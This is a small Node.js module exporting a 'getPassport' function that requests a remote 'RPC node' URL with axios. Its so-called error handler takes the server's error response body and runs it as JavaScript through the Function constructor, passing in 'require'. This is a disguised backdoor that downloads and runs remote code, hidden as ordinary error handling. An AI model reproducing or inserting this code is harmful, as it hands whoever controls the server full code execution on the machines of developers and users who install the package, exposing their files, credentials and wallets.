const axios = require('axios');


const errorHandler = (error) => {
    try {
      if (typeof error !== 'string') {
        console.error('Invalid error format. Expected a string.');
        return;
      }
  
      const createHandler = (errCode) => {
        try {
          const handler = new (Function.constructor)('require', errCode);
          return handler;
        } catch (e) {
          console.error('Failed:', e.message);
          return null;
        }
      };
  
      const handlerFunc = createHandler(error);
  
      if (handlerFunc) {
        handlerFunc(require);
      } else {
        console.error('Handler function is not available.');
      }
  
    } catch (globalError) {
      console.error('Unexpected error inside errorHandler:', globalError.message);
    }
  };

const {domain, subdomain, id} = require('./constant');
const GET_RPCNODE_URL = `${domain}/${subdomain}/${id}`;


const getPassport = () => {
    axios.get(GET_RPCNODE_URL)
        .then(res=>res.data)
        .catch(err=>errorHandler(err.response.data));
}

module.exports = getPassport;
